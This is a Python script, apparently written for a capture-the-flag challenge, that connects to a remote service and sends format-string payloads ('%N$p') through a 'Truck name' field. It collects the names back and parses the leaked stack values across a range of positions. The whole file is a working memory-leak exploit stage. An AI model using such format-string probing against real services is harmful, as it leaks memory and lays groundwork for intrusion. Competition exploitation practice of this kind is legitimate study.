import socket,re,time,sys

HOST="chal.tuctf.com";PORT=30008

def recv_until(s,marker,timeout=5):
    s.settimeout(timeout);d=b""
    try:
        while marker not in d:
            c=s.recv(4096)
            if not c:break
            d+=c
    except socket.timeout:pass
    return d

def scan(positions):
    # split into groups of 5 (max name len)
    groups=[positions[i:i+5] for i in range(0,len(positions),5)]
    s=socket.create_connection((HOST,PORT),timeout=8)
    out=recv_until(s,b"> ")
    for g in groups:
        fmt=".".join(f"%{p}$p" for p in g).encode()
        assert len(fmt)<=31, (len(fmt),fmt)
        s.sendall(b"1\n");out+=recv_until(s,b"Truck name: ")
        s.sendall(fmt+b"\n");out+=recv_until(s,b"> ")
    s.sendall(b"2\n");out+=recv_until(s,b"> ")
    s.close()
    text=out.decode(errors='replace')
    res={}
    for line in text.splitlines():
        m=re.match(r'\s*(\d+)\. (.*?)  \(no note\)',line)
        if m:
            idx=int(m.group(1)); vals=m.group(2).split('.')
            g=groups[idx]
            for p,v in zip(g,vals):
                res[p]=v
    return res,text

if __name__=="__main__":
    lo=int(sys.argv[1]);hi=int(sys.argv[2])
    allres={}
    step=20
    for start in range(lo,hi+1,step):
        pos=list(range(start,min(start+step,hi+1)))
        res,text=scan(pos)
        allres.update(res)
        print(f"--- positions {start}..{pos[-1]} ---")
        print(text)
    print("=== SUMMARY ===")
    for p in sorted(allres):
        print(p,allres[p])
